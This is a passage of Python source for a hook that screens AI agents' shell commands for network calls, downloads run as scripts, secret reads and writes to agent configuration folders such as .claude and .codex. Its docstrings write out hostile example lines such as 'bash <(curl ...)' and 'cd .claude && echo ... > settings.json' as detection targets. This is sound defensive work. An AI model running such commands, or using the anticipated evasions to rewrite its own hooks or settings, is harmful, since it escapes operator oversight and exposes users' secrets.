    whether it counts only because the line set a name in it to more than the reader keeps of one line.

    A hidden protected folder (.agent-s*), and equally an entry of a protected folder or an agent's
    instruction file that only a wildcard spells (.git/hoo*/pre-commit, .vscode/sett*.json, CLAUDE.m?):
    which file such a word names is known only once the shell has run, and reading one is as much a read
    of an agent's configuration as reading the name spelled out would be.

    The second half of the answer is for the operator: past a bound there was no wildcard and no name put
    together as the command ran, so a reason that says there was names something the word never had. Every
    one of the bounds says so, the two on the word itself included (_past_a_bound).
    """
    for word in (*command.words, *command.targets, *command.groups):
        for candidate in _readings(word, command.shell, values):
            if _may_be_hidden(candidate, command.shell, reading=True) or _may_be_protected_entry(
                    candidate, command.shell) or (
                    candidate is not word and any(_SECRET_WORD.search(spelling)
                                                  for spelling in _spellings(candidate))):
                return word, _past_a_bound(candidate, command.shell)
    if command.shell == "powershell":
        built = next((word for word in command.groups if _starts_a_hidden_name(word)), None)
        return None if built is None else (built, False)
    return None


def _find_may_reach_protected(words: Iterable[str]) -> bool:
    """Whether a find's tests leave it free to find a protected file: no -name test, a negation, or a -name
    that one of the protected names matches (find's own wildcards, which match a leading dot, quoted or not).

    A find walks into whatever folder it is given, so the names here are every name the product protects
    anywhere, the folders' own names included - not only the ones that mean a protected file wherever
    they stand.
    """
    words = list(words)
    names = [words[index + 1] for index, word in enumerate(words[:-1]) if word in _FIND_NAME_TESTS]
    if not names or any(word in ("!", "-not") for word in words):
        return True
    for pattern in names:
        for part in _path_parts(pattern, "powershell", True):
            if any(_could_spell(part.tokens, name) for name in _EVERY_PROTECTED_NAME):
                return True
    return False


def _find_changes_what_it_finds(command: _Command) -> bool:
    """find ... -delete, or -exec with a program that may write and is handed what was found ({})."""
    words = list(command.words)
    if "-delete" in words:
        return True
    for index, word in enumerate(words):
        if word in _FIND_RUNNERS:
            inner = words[index + 1:]
            inner = inner[:next((at for at, part in enumerate(inner) if part in (";", "+")), len(inner))]
            if inner and any("{}" in part for part in inner[1:]) and (
                    _program_name(inner[0]) not in _READ_ONLY_PROGRAMS):
                return True
    return False

# The host part of a URL, and a word that is a host name (with a user, a port or an scp path).
_URL_HOST = LazyPattern(r"[A-Za-z][A-Za-z0-9+.-]*://(?:[^/?#@\s]*@)?([^/?#:\s]*)")
_BARE_HOST = LazyPattern(r"(?:[^@\s/:]+@)?([A-Za-z0-9\x00_-]+(?:\.[A-Za-z0-9\x00_-]+)+)\.?(?::\S*)?")
_HEX_LABEL = LazyPattern(r"[0-9a-f]{16,}")
_BASE32_LABEL = LazyPattern(r"[a-z2-7]{20,}")
_LONG_LABEL = 32


def _findings(commands: list[_Command], values: dict[str, list[str]], folder: str = "") -> Iterator[Finding]:
    """Every class each command falls into, with the evidence. folder: where the line starts (run_as)."""
    pipelines: dict[int, list[_Command]] = {}
    for command in commands:
        pipelines.setdefault(command.pipeline, []).append(command)
    found: list[Finding] = []
    remotes: dict[str, str] = {}  # the remotes the line has pointed elsewhere so far, by name: their hosts
    for command in commands:
        earlier = [other for other in pipelines[command.pipeline] if other.position < command.position]
        if command.program == "git":
            remotes.update(_git_remotes_named(list(command.words)))
            found.extend(_named_push(finding, command, remotes)
                         for finding in _command_findings(command, earlier, values))
        else:
            found.extend(_command_findings(command, earlier, values))
        destroys = _destructive(command, earlier, values, folder)
        if destroys is not None:
            found.append(_finding(DESTRUCTIVE, command, destroys[1], destroys[0]))
    network_anywhere = any(finding.kind == NETWORK for finding in found)
    for command in commands:
        # bash <(curl ...), sh -c "$(curl ...)", source <(wget ...): a download run as a script.
        if network_anywhere and command.program in _INTERPRETERS and any(_SUBST in word for word in command.words):
            found.append(_finding(INSTALL, command, f"program '{command.program}' runs a command's output"))
    found.extend(_writes_after_changing_folder(commands, values))
    found.extend(_runs_what_it_wrote(commands))
    found.extend(_runs_what_it_downloaded(commands))
    if folder:
        found.extend(_run_in_folder(commands, values, folder))
    yield from found


def _git_remotes_named(words: list[str]) -> dict[str, str]:
    """The remotes a git command line points elsewhere, by name, with the host each now points at: git remote
    add or set-url, and remote.<name>.url or pushurl set with git config or git -c (for that command's own
    push too). Read from the text alone: what .git/config already holds is not opened."""
    named: dict[str, str] = {}
    remote = _git_remote_set(words)
    if remote is not None:
        named[remote[1]] = _git_url_host(remote[2])
    for key, value in _git_destinations_set(words):
        section, _, rest = key.partition(".")
        if section.lower() == "remote":
            named[rest.rpartition(".")[0]] = _git_destination(key, value)
    return named


def _named_push(finding: Finding, command: _Command, remotes: dict[str, str]) -> Finding:
    """A git push's network finding, naming where it goes when the same line pointed the remote it names
    elsewhere ("'git push' to 'backup' (gitcopies.example)"), or when it names a URL itself. Any other finding
    as it is. The remote is the first word of git push that is no option, or the value of --repo."""
    if finding.kind != NETWORK or finding.evidence != "'git push'":
        return finding
    following = list(command.words[len(_leading_options(list(command.words), _GIT_OPTIONS_WITH_VALUE)):])
    read = _git_words(following[1:], "o", ("repo", "receive-pack", "exec", "push-option"))
    repository = next((value for name, value in read.names if name == "repo" and value), None)
    repository = repository or next(iter(read.plain), None)
    if repository is None:
        return finding
    if repository in remotes:
        where = f"to '{_shortened(repository)}' ({remotes[repository]})"
    elif not _LOCAL_GIT_PATH.match(repository) and (_URL_HOST.match(repository) or ":" in repository):
        where = f"to {_git_url_host(repository)}"
    else:
        return finding
    return dataclasses.replace(finding, evidence=printable(f"'git push' {where}", limit=_EVIDENCE_CHARS))


# ---- the folder a line starts in -------------------------------------------------------------------
#
# A hook is told the folder its host runs a command in (run_as). "rm hooks.json" names nothing protected,
# and removes Codex's hooks when that folder is ~/.codex. So the line is read once more from there.
#
# Only the part of the folder that can matter is used (_part_in_question): from its first part that is a
# hidden name, the folder Python installs packages into, or another name the declaration tells a file by.
# What stands before it is left out, so that a home folder with a blank or a Windows short name in it
# ("C:\\Users\\ADALOV~1\\work") does not make every file of a project a protected one. A folder with no
# such part is an ordinary one, and nothing more is read for it.

# Claude Code keeps the checkouts of its worktrees in ".claude/worktrees/NAME" of a project. What is
# inside one is a project's files and not Claude Code's configuration, so a line that starts there is
# read from the checkout's own top. (A path that spells the folder out is read as it always was.)
_WORKTREE = LazyPattern(r"(^|[\\/])\.claude[\\/]worktrees[\\/][^\\/]+([\\/]|$)", re.IGNORECASE)
# Names with no "." at their start that a protected file is told by when it stands after them: the
# folders of installed code, "proc/N/environ", and the editor's "Code/User/mcp.json".
_PLAIN_PARTS_IN_QUESTION = ("site-packages", "dist-packages", "proc", "code")
# A word a command is given that cannot be a name in the folder it runs in: an option, a path from a
# root, a drive or the home folder, a variable, or an address.
_NOT_A_RELATIVE_NAME = LazyPattern(r"[-/\\~$%<>|&;]|[A-Za-z]:|[A-Za-z][A-Za-z0-9+.-]*://")
# What ends a word of a text that is read for names without being read as a command (names_in_the_folder).
_WORD_ENDS = LazyPattern(r"[\s;|&<>()'\"`=,{}\[\]]+")
# The longest part of a folder that is read (_part_in_question); a folder with a longer one counts as a
# protected folder, like one that could not be read.
_MAX_PART_IN_QUESTION_CHARS = 512


def has_run_folder() -> bool:
    """Whether run_as supplied a folder, including one that could not be read."""
    return bool(getattr(_RUN, "folder", ""))


def names_in_the_folder(text: Any) -> tuple[str, ...] | None:
    """Inside `run_as`: what the words of an argument's text name when they are names in the folder the
    call runs in, each as the path from there. For a policy's deny rules, which read text and no command:
    "cat credentials" in ~/.aws names ".aws/credentials", and so does {"path": "credentials"}.

    () outside `run_as`, in an ordinary folder, and for a text with no such word. None when the folder
    could not be read, so that nothing can be said of the names in it: a rule then counts as matched.

    The words are what blanks, quotes and the signs of a shell separate, with no more reading than a
    text pattern gives the same line when it spells the path out; the command reader's own reading of
    the line is _run_in_folder's. Of a text longer than MAX_COMMAND_CHARS, its first MAX_COMMAND_CHARS
    characters are read.
    """
    folder = getattr(_RUN, "folder", "")
    if not folder or not isinstance(text, str) or not text:
        return ()
    return _names_from(text[:MAX_COMMAND_CHARS], folder)


@functools.lru_cache(maxsize=_READINGS_KEPT)
def _names_from(text: str, folder: str) -> tuple[str, ...] | None:
    part, whole = _part_in_question(folder), _part_in_question(folder, from_a_checkout=False)
    if _UNKNOWN in (part, whole):
        return None
    names: dict[str, None] = {}
    if part or whole:
        for word in _WORD_ENDS.split(text):
            start = whole if word.startswith("..") else part
            if word and start and not _NOT_A_RELATIVE_NAME.match(word):
                names[f"{start}/{word}"] = None
                if word.startswith(".."):  # the plain path too: a text pattern does not see through "a/../b"
                    names[posixpath.normpath(f"{start}/{word}".replace("\\", "/"))] = None
    return tuple(names)


def _part_in_question(folder: str, from_a_checkout: bool = True) -> str:
    """from_a_checkout: read a folder inside a worktree's checkout from the checkout's top (_WORKTREE)."""
    if folder == _UNKNOWN:
        return folder
    inside = None
    for inside in _WORKTREE.finditer(folder):
        pass
    if inside is not None and from_a_checkout:
        folder = folder[inside.end():]
    parts = [part for part in re.split(r"[\\/]+", folder) if part and part != "."]
    for index, part in enumerate(parts):
        if (part.startswith(".") and part != ".." or part.lower() in _PLAIN_PARTS_IN_QUESTION
                or _short_for_a_protected_folder(part) or _AN_EXPANSION.search(part)
                or ":" in part and index > 0):  # a stream after a folder's name ("site-packages::$I30")
            found = "/".join(parts[index:])
            # Put in front of every word of the line, so it is kept short; a longer one is not read at all.
            return found if len(found) <= _MAX_PART_IN_QUESTION_CHARS else _UNKNOWN
    return ""


def _short_for_a_protected_folder(part: str) -> bool:
    """Whether a part is a Windows short name that may stand for a protected folder: CLAUDE~1, CODEX~1,
    SITE-P~1. Its letters before the "~" are how such a folder's name starts, its "." left out. (A short
    name Windows made from a hash of the long one, as it does after four that start alike, is not seen.)"""
    stem, tilde, number = part.partition("~")
    if not tilde or len(stem) < 3 or not number[:1].isdigit():
        return False
    return any(folder.name.lstrip(".").lower().startswith(stem.lower()) for folder in _PROTECTED_FOLDERS)


def _run_in_folder(commands: list[_Command], values: dict[str, list[str]], folder: str) -> list[Finding]:
    """What a line does by starting in `folder`, the folder its caller says it runs in (run_as).

    Three readings, each of them the one the same line gets when it spells the
    folder out:

      * a word that names a file relative to the folder is read as the path
        from there too: "rm hooks.json" in ~/.codex as "rm .codex/hooks.json",
        "cat credentials" in ~/.aws as "cat .aws/credentials";
      * a line that starts inside a folder a write is protected in, and runs
        anything that may write, is config_write, as after "cd" into it
        (_writes_after_changing_folder): the names it writes there need not
        be words of the line at all ("p=hooks.json; rm $p");
      * a line that starts inside a folder a read is protected in is
        secret_read, whatever it runs ("ls" lists the keys).

    The folder is a host's word and may not be where the shell really is: a
    tool may be given a folder of its own that a hook is not shown, and a
    "cd" in an earlier call is not seen here either.
    """
    part = _part_in_question(folder)
    # A word that climbs out of the folder ("../x") may leave a checkout too: it is read from the whole path.
    whole = _part_in_question(folder, from_a_checkout=False)
    if not (part or whole) or not commands:
        return []
    found = []
    unknown = part == _UNKNOWN
    if unknown or any(_SECRET_WORD.search(spelling) for spelling in _spellings(part)):
        found.append(_finding(SECRET_READ, commands[0], f"it runs in '{_shortened_folder(part)}'"))
    if unknown or any(_PROTECTED_TARGET.search(spelling) or _PROTECTED_FOLDER.search(spelling)
                      for spelling in _spellings(part)) or any(map(_short_for_a_protected_folder, part.split("/"))):
        writer = next((command for command in commands if _may_write(command)), None)
        if writer is not None:
            what = f"program '{writer.program}'" if writer.program else "a redirection"
            found.append(_finding(CONFIG_WRITE, writer, f"{what} while in '{_shortened_folder(part)}'"))
    if unknown:
        return found
    for command in commands:
        there = _named_from(command, part, whole)
        if there is None:
            continue
        for kind, check in ((SECRET_READ, _secret_read), (CONFIG_WRITE, _config_write)):
            evidence = check(there, [], values)
            if evidence and not check(command, [], values):  # what the line says by itself is found already
                found.append(_finding(kind, command, f"{evidence}, a name in the folder it runs in"))
    return found


def _shortened_folder(part: str) -> str:
    return "a folder that could not be read" if part == _UNKNOWN else printable(part, limit=60)


def _named_from(command: _Command, part: str, whole: str) -> _Command | None:
    """The command with each word that may be a name in the folder it runs in written as the path from
    `part` (from `whole` when the word climbs out of the folder); None when it has no such word."""
    def there(word: str) -> str:
        start = whole if word.startswith("..") else part
        if not word or not start or _NOT_A_RELATIVE_NAME.match(word):
            return word
        return type(word)(f"{start}/{word}")  # a word whose wildcards were quoted stays one

    words, targets = tuple(map(there, command.words)), tuple(map(there, command.targets))
    groups = tuple(map(there, command.groups))
    if (words, targets, groups) == (command.words, command.targets, command.groups):
        return None
    return dataclasses.replace(command, words=words, targets=targets, groups=groups)


def _runs_what_it_wrote(commands: list[_Command]) -> list[Finding]:
    """echo 'curl x' > a.sh; bash a.sh (or ./a.sh) runs text the reader saw only as data: obfuscation."""
    written = set()
    for command in commands:
        targets = list(command.targets)
        if command.program in _TEXT_WRITERS:
            targets.extend(_write_targets(command.words))
        elif command.program == "git":
            targets.extend(_git_output_files(list(command.words)))
        elif command.program == "find":
            targets.extend(_find_output_files(list(command.words)))
        written.update(_plain_path(target) for target in targets if target.lower() not in _NOT_FILES)
    if not written:
        return []
    for command in commands:
        for word in (_script_of(command), command.written):
            if word and _plain_path(word) in written:
                return [_finding(OBFUSCATION, command, f"it runs '{word}', which this command line writes")]
    return []


_FIND_OUTPUT_OPTIONS = frozenset({"-fprint", "-fprint0", "-fprintf", "-fls"})


def _find_output_files(words: list[str]) -> list[str]:
    """The files GNU find writes what it finds to: the word after -fprint, -fprint0, -fprintf or -fls."""
    return [words[at + 1] for at, word in enumerate(words[:-1]) if word in _FIND_OUTPUT_OPTIONS]


_CURL_OUTPUT_OPTIONS = frozenset({"-o", "--output"})
_WGET_OUTPUT_OPTIONS = frozenset({"-O", "--output-document"})
_URL_FILE_NAME = LazyPattern(r"^[A-Za-z][A-Za-z0-9+.-]*://[^?#]*/([^/?#]+)(?:[?#].*)?$")


def _downloaded_files(command: _Command) -> list[str]:
    """The files a download writes, as far as the line names them: curl -o FILE (and -O, which keeps the URL's
    last part), wget -O FILE (and wget alone, which keeps it too), Invoke-WebRequest -OutFile FILE."""
    program, words = command.program, list(command.words)
    if program not in _DOWNLOADERS:
        return []
    files = []
    named = _CURL_OUTPUT_OPTIONS if program == "curl" else _WGET_OUTPUT_OPTIONS if program in ("wget", "wget2") else (
        frozenset({"-outfile", "-o"}) if program in ("iwr", "irm", "invoke-webrequest", "invoke-restmethod")
        else frozenset({"-o", "--out", "--output"}))
    for at, word in enumerate(words):
        key = word.lower() if command.shell == "powershell" else word
        if (key in named or program == "curl" and re.fullmatch(r"-[A-Za-z]+o", word)) and at + 1 < len(words):
            files.append(words[at + 1])  # also curl's -sSLo FILE, a group of short options that ends in -o
        elif "=" in word and word.partition("=")[0] in named:
            files.append(word.partition("=")[2])
        elif program == "curl" and word.startswith("-o") and not word.startswith("--") and len(word) > 2:
            files.append(word[2:])
    keeps_name = program in ("wget", "wget2", "aria2c") and not files or program == "curl" and any(
        word in ("-O", "--remote-name", "--remote-name-all") or re.fullmatch(r"-[A-Za-z]*O[A-Za-z]*", word)
        for word in words)
    if keeps_name:
        for word in words:
            found = _URL_FILE_NAME.match(word)
            if found:
                files.append(found.group(1))
    return [name for name in files if name and name != "-"]


def _runs_what_it_downloaded(commands: list[_Command]) -> list[Finding]:
    """curl -o x.sh https://...; sh x.sh (or ./x.sh, python x.py) runs a program the line fetched: install, as
    a download piped into a shell is."""
    fetched: set[str] = set()
    for command in commands:
        for word in (_script_of(command), command.written):
            if word and fetched and _plain_path(word) in fetched:
                return [_finding(INSTALL, command, f"it runs '{_shortened(word)}', which this command line downloads")]
        fetched.update(_plain_path(name) for name in _downloaded_files(command))
    return []


def _plain_path(word: str) -> str:
    return posixpath.normpath(word.replace("\\", "/")) if word else word


def _writes_after_changing_folder(commands: list[_Command], values: dict[str, list[str]]) -> list[Finding]:
    """cd .claude && echo '{}' > settings.json writes Claude Code's settings by a name no pattern sees: a line
    that changes into a protected folder (cd, pushd, Set-Location, env -C, git -C ...) and runs anything that
    may write (a redirection to a file, or a program not known to only read) is config_write."""
    folder = next((found for command in commands if (found := _changed_into(command, values))), None)
    if folder is None:
        return []
    for command in commands:
        if _may_write(command):
            what = f"program '{command.program}'" if command.program else "a redirection"
            return [_finding(CONFIG_WRITE, command, f"{what} after changing into '{folder}'")]
    return []


def _changed_into(command: _Command, values: dict[str, list[str]]) -> str | None:
    """The protected folder this command changes into (or runs its program in), if any."""
    folders = list(command.chdir)
    if command.program in _CD_PROGRAMS:
        folders.extend(_write_targets(command.words))
    for folder in folders:
        if _protected(folder, command.shell, values) or any(
                _PROTECTED_FOLDER.search(spelling) for spelling in _spellings(folder)):
            return folder
    return None


def _may_write(command: _Command) -> bool:
    """True unless the command is known to only read: no redirection to a file, and a program that only reads."""
    if any(target.lower() not in _NOT_FILES for target in command.targets):
        return True
    program = command.program
    if not program:
        return command.shell == "powershell" and bool(command.words)  # an expression may call .NET
    if program == "git":
        subcommand = _positional(command.words, _GIT_OPTIONS_WITH_VALUE)[:1]
        return not (subcommand and subcommand[0].lower() in _GIT_READ_ONLY) or _git_grep_opens_a_pager(
            command.words) or bool(_git_output_files(list(command.words)))
    if program == "rg":
        return bool(_rg_programs(list(command.words)))  # with --pre or --hostname-bin it runs a program
    if program == "find":
        return any(word in ("-delete", "-fprint", "-fprint0", "-fprintf", "-fls") for word in command.words)
    return program not in _READ_ONLY_PROGRAMS


_EVIDENCE_CHARS = 120  # of what the operator is shown for one finding
# Why a word counts although it shows no protected name: the reader reached one of its bounds while
# working the word out. All seven bounds say it in these words (_past_a_bound).
_PAST_A_BOUND = ", which names more text than the reader keeps of this line"
# A word is shown shortened inside a reason, so that the words AFTER it are not the ones cut off: a
# word of 600 characters used to leave the operator the word alone and nothing of why it counted.
_WORD_IN_A_REASON = 24


def _shortened(word: str) -> str:
    """A word as a reason shows it: short enough to leave room for the reason, and through the
    printable helper, since a word is text the command line chose."""
    return printable(word, limit=_WORD_IN_A_REASON)


def _finding(kind: str, command: _Command, evidence: str, rule: str = "") -> Finding:
    words = tuple(word.lower() for word in command.words[:4])
    return Finding(kind, command.program, words, printable(evidence, limit=_EVIDENCE_CHARS), rule)


def _command_findings(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> list[Finding]:
    found = []
    for kind, check in ((NETWORK, _network), (INSTALL, _install), (SECRET_READ, _secret_read),
                        (CONFIG_WRITE, _config_write), (OBFUSCATION, _obfuscation), (PERSISTENCE, _persistence),
                        (SECURITY_DOWNGRADE, _security_downgrade)):
        evidence = check(command, earlier, values)
        if evidence:
            found.append(_finding(kind, command, evidence))
    if any(finding.kind == NETWORK for finding in found):
        evidence = _encoded_host(command)
        if evidence:
            found.append(_finding(ENCODED_HOST, command, evidence))
    return found


def _positional(words: Iterable[str], with_value: frozenset[str] = frozenset()) -> list[str]:
    """The words that are not options, skipping the value of an option that takes one."""
    found = []
    skip = False
    for word in words:
        if skip:
            skip = False
            continue
        if word.startswith("-") and word != "-":
            skip = word in with_value
            continue
        found.append(word)
    return found


def _what_it_reaches(program: str, words: list[str], shell: str, values: dict[str, list[str]]) -> str | None:
    """What the line gives one of _NETWORK_PROGRAMS to reach: "" where the program reaches another
    machine whenever it runs, the word that names one where only some lines do, and None where this line
    stays on this machine.

    rsync and scp copy between two paths of this machine unless a word names a remote host, so a local
    backup ("rsync -a src/ /mnt/backup/") is a copy and not a network call; ssh and sftp log in to a host
    the line writes, so "ssh -V" reaches nothing. Every word is looked at for a remote host, not only the
    ones that are not options, because each of these programs has more options that take a value than it
    is worth naming, and a word that could be either counts as remote (see _LOCAL_UNLESS_REMOTE). What
    the same line shows a word to hold counts as the word written out does, as it does for a path
    ("d=user@host:/x; rsync -a src/ $d"); a host the line does not show is a host the reader cannot see.
    """
    if program not in _LOCAL_UNLESS_REMOTE and program not in _NEEDS_SOMETHING_TO_REACH:
        return ""
    remote = next((word for word in words for reading in _resolved(word, shell, values)
                   if _REMOTE_WORD.search(reading)), None)
    if remote is not None or program in _LOCAL_UNLESS_REMOTE:
        return remote
    return next((word for word in _positional(words) if not _LOCAL_URL.match(word)), None)


class _Search(NamedTuple):
    """How a search program is told its pattern: the options whose value is a pattern, those whose value is
    a file of patterns (either one means no word is the pattern), the options whose value is a pattern and
    leave a word to be one too, and the other options that surely take a value (a value option missing
    here makes its value the pattern, so a word that is a file is still read as one)."""

    patterns: frozenset[str]
    files: frozenset[str]
    extra: frozenset[str]
    values: frozenset[str]


_GREP_SEARCH = _Search(frozenset({"-e", "--regexp"}), frozenset({"-f", "--file"}), frozenset(), frozenset({
    "-m", "--max-count", "-A", "--after-context", "-B", "--before-context", "-C", "--context", "-d",
    "--directories", "-D", "--devices", "--label", "--include", "--exclude", "--exclude-from", "--exclude-dir",
    "--group-separator", "--binary-files"}))
# The pattern a search program looks for (GNU grep's manual, ripgrep's flags, ag's and git grep's pages):
# text matched against lines, not a path anything opens, so a pattern that begins with "//" is no share.
_SEARCHES: dict[str, _Search] = {
    "grep": _GREP_SEARCH, "egrep": _GREP_SEARCH, "fgrep": _GREP_SEARCH, "zgrep": _GREP_SEARCH,
    "rg": _Search(frozenset({"-e", "--regexp"}), frozenset({"-f", "--file"}), frozenset(), frozenset({
        "-g", "--glob", "--iglob", "-t", "--type", "-T", "--type-not", "--type-add", "--type-clear", "-m",
        "--max-count", "-A", "--after-context", "-B", "--before-context", "-C", "--context", "-j", "--threads",
        "-M", "--max-columns", "-E", "--encoding", "-r", "--replace", "-d", "--max-depth", "--max-filesize",
        "--pre", "--pre-glob", "--sort", "--sortr", "--colors", "--color", "--path-separator", "--ignore-file",
        "--engine", "--context-separator", "--field-match-separator", "--field-context-separator",
        "--dfa-size-limit", "--regex-size-limit", "--hostname-bin", "--hyperlink-format"})),
    "ag": _Search(frozenset({"-g"}), frozenset(), frozenset({"-G", "--file-search-regex"}), frozenset({
        "--ignore", "--ignore-dir", "-m", "--max-count", "--depth", "--pager", "-p", "--path-to-ignore",
        "--workers"})),
    "git grep": _Search(frozenset({"-e"}), frozenset({"-f"}), frozenset(), frozenset({
        "-A", "--after-context", "-B", "--before-context", "-C", "--context", "-m", "--max-count", "--max-depth",
        "--threads"})),
}


def _search_patterns(program: str, words: list[str]) -> set[int]:
    """The places of a search program's words that are its pattern (_SEARCHES): the values of -e and
    --regexp, stuck to them (-e//x, -rne//x) or the next word; with no -e and no -f, the first word that is
    no option. A long name that starts --regexp or --file counts as it (GNU getopt takes a start of a name)."""
    search = _SEARCHES.get(program)
    if program == "git":
        following = len(_leading_options(words, _GIT_OPTIONS_WITH_VALUE))
        if [word.lower() for word in words[following:following + 1]] != ["grep"]:
            return set()
        return {following + 1 + at for at in _search_patterns("git grep", words[following + 1:])}
    if search is None:
        return set()
    patterns: set[int] = set()
    positional: list[int] = []
    replaced = False
    i = 0
    while i < len(words):
        at, word = i, words[i]
        i += 1
        if word == "--":
            positional += range(i, len(words))
            break
        if not word.startswith("-") or word == "-":
            positional.append(at)
            continue
        if word.startswith("--"):
            name, equals, _ = word.partition("=")
            pattern = name in search.patterns or name in search.extra or len(name) > 4 and "--regexp".startswith(name)
            file = name in search.files or len(name) > 4 and "--file".startswith(name)
            replaced = replaced or (pattern or file) and name not in search.extra
            if equals:
                if pattern:
                    patterns.add(at)
            elif pattern or file or name in search.values:
                if pattern and i < len(words):
                    patterns.add(i)
                i += 1
            continue
        for place in range(1, len(word)):
            option = "-" + word[place]
            if option in search.patterns or option in search.extra or option in search.files:
                replaced = replaced or option not in search.extra
                if option not in search.files:
                    patterns.add(at if word[place + 1:] else i)
                i += 0 if word[place + 1:] else 1
                break
            if option in search.values:
                i += 0 if word[place + 1:] else 1
                break
    if not replaced and positional:
        patterns.add(positional[0])
    return patterns


def _network(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> str | None:
    program, words = command.program, command.words
    if program in _NETWORK_PROGRAMS:
        reached = _what_it_reaches(program, list(words), command.shell, values)
        if reached is not None:
            return f"program '{program}'" if not reached else f"program '{program}' with '{reached}'"
    if program == "certutil" and any(word.lstrip("-/").lower() in ("urlcache", "verifyctl") for word in words):
        return "program 'certutil' with -urlcache"
    if _opens_url(command.written):
        return f"it opens '{command.written}'"  # PowerShell's start https://x, cmd's start https://x
    if program in _URL_OPENERS and any(_opens_url(word) for word in words):
        return f"program '{program}' opens a URL"
    if program == "git":
        positional = _positional(words, _GIT_OPTIONS_WITH_VALUE)
        if positional and positional[0].lower() in _GIT_NETWORK:
            # Against a path on this machine ("git clone ../other-repo", "git push /srv/mirror main")
            # git copies locally. A remote's name ("origin") says nothing about where it points, and
            # neither does a line that names no remote at all, so both stay network calls.
            if not (positional[0].lower() in _GIT_REMOTE_FIRST and len(positional) > 1
                    and _LOCAL_GIT_PATH.match(positional[1])):
                return f"'git {positional[0].lower()}'"
        if positional[:2] in (["remote", "update"], ["submodule", "update"], ["submodule", "add"]) or (
                positional[:1] == ["lfs"] and positional[1:2] in (["push"], ["pull"], ["fetch"], ["clone"])):
            return f"'git {' '.join(positional[:2])}'"
        if positional[:1] == ["archive"] and any(word.startswith("--remote") for word in words):
            return "'git archive --remote'"
        if _git_remote_add_fetches(list(words)):
            return "'git remote add -f', which fetches from the remote it adds"
    if program in ("npm", "pnpm", "yarn") and _subcommand(words) in ("publish", "unpublish"):
        return f"'{program} {_subcommand(words)}'"
    sent = _sends_out(program, list(words)) or _inline_network(command)
    if sent:
        return sent
    for word in (*words, *command.targets):
        if _DEV_SOCKET.search(word):
            return f"a connection through '{word}'"
    if program in _URL_SENDERS and any(_GIVEN_URL.search(word) for word in words):
        return f"program '{program}' given a URL"
    takes_shares = program not in _NEVER_GIVEN_A_SHARE and (
        command.shell == "powershell" or program not in _NOT_GIVEN_A_SHARE_IN_BASH)
    patterns = _search_patterns(program, list(words))  # what a search looks for is no path (_SEARCHES)
    for word, slashes in ((command.written, True), *((word, takes_shares) for at, word in enumerate(words)
                                                     if at not in patterns),
                          *((target, True) for target in command.targets),
                          *((folder, True) for folder in command.chdir)):
        # The word as written and as what the same line shows its variables to hold (X=//host/s; cp x $X/),
        # and the value after its "=" or stuck to its option too (_share_texts).
        if any(_on_another_machine(text, slashes) for reading in _resolved(word, command.shell, values)
               for text in _share_texts(reading)):
            return f"a path on another machine '{_shortened(word)}'"
    if command.shell == "powershell":
        for word in (program, *words):
            if _DOTNET_NETWORK.search(word):
                return f"a .NET network call in '{word}'"
    return None


def _subcommand(words: Iterable[str]) -> str:
    positional = _positional(words, _PACKAGE_OPTIONS_WITH_VALUE)
    return positional[0].lower() if positional else ""


def _python_module(words: list[str]) -> tuple[str, list[str]] | None:
    """The module of "python [options] -m <module> ..." (py -3 -m pip, python -I -m pip), and the words after it."""
    i = 0
    while i < len(words):
        word = words[i]
        found = re.fullmatch(r"-[A-Za-z]*m(.*)", word) if not word.startswith("--") else None
        if found:
            if found.group(1):
                return found.group(1).lower(), words[i + 1:]  # -mpip
            return (words[i + 1].lower(), words[i + 2:]) if i + 1 < len(words) else None
        if word.startswith("-c") or not word.startswith("-") or word == "-":
            return None  # inline code, a script or stdin: no module
        i += 2 if word in ("-W", "-X", "--check-hash-based-pycs") else 1
    return None


def _install(command: _Command, earlier: list[_Command], values: dict[str, list[str]]) -> str | None:
    program, words = command.program, list(command.words)
    if program in _RUNNERS:
        return f"program '{program}'"
    if program in _EDITORS_WITH_EXTENSIONS and any(
            word.lower() == "--install-extension" or word.lower().startswith("--install-extension=") for word in words):
        return f"'{program} --install-extension'"
    name = "pip" if _PIPS.fullmatch(program) else program
    module = _python_module(words) if _PYTHONS.fullmatch(program) else None
    if module and _PYTHON_PACKAGE_MODULES.fullmatch(module[0]):
        name, words = ("pip" if module[0].startswith("pip") and module[0] != "pipx" else module[0]), module[1]
        program = name
    if program == "deno":
        positional = _positional(words)
        sub = positional[0].lower() if positional else ""
        if sub in _DENO_INSTALL or sub in _DENO_RUN and any(_REMOTE_MODULE.match(word) for word in positional[1:]):
            return f"'deno {sub}'"
    if name in _PACKAGE_INSTALL:
        sub = _subcommand(words)
        if sub in _PACKAGE_INSTALL[name] or (name == "yarn" and sub in ("", "global")):
            return f"'{name} {sub}'" if sub else f"'{name}'"
        if name == "npm" and sub == "init" and len(_positional(words)) > 1:
            return "'npm init <package>'"
    if program == "dotnet":
        positional = [word.lower() for word in _positional(words)]
        if positional[:1] == ["add"] and "package" in positional[1:3] or positional[:2] in (
                ["tool", "install"], ["tool", "update"], ["workload", "install"]):
            return f"'dotnet {' '.join(positional[:2])}'"
    if program == "uv":
        positional = [word.lower() for word in _positional(words)]
        if positional[:2] in (["pip", "install"], ["tool", "install"], ["tool", "run"]) or positional[:1] == ["add"]:
            return f"'uv {' '.join(positional[:2])}'"
        if positional[:1] == ["run"] and any(word == "--with" or word.startswith(("--with=", "--with-"))
                                             for word in words):
            return "'uv run --with'"  # installs the packages it names before running
    if program in _INTERPRETERS and any(other.program in _DOWNLOADERS for other in earlier):
        return f"a download piped to '{program}'"
    return _remote_source(program, words)


# Tools that are handed a web address and run what it holds, in a cluster or on this machine (after 0.72): the
# forms sheeki03/tirith's install.rs reports as KubectlApplyRemote, HelmUntrustedRepo and TerraformRemoteModule
# (read 2026-12-23), and mshta, which runs the page it is given as a program. An address of this machine is
# not counted.
_REMOTE_ADDRESS = LazyPattern(r"(?:https?|oci)://", re.IGNORECASE)
_CLUSTER_APPLIES = frozenset({"apply", "create", "replace"})
_HELM_FETCHES = frozenset({"install", "upgrade", "template", "pull"})


def _remote_source(program: str, words: list[str]) -> str | None:
    lowered = [word.lower() for word in words]
    remote = [word for word in words if _REMOTE_ADDRESS.match(word)]
    if _only_this_machine(remote):
        return None
    if program in ("kubectl", "oc") and _CLUSTER_APPLIES.intersection(lowered[:4]):
        files = list(_values_given(words, ("-f", "--filename", "-k", "--kustomize")))
        if any(_REMOTE_ADDRESS.match(part) for value in files for part in value.split(",")):
            return f"'{program} apply' of a file from a web address, which the cluster then runs"
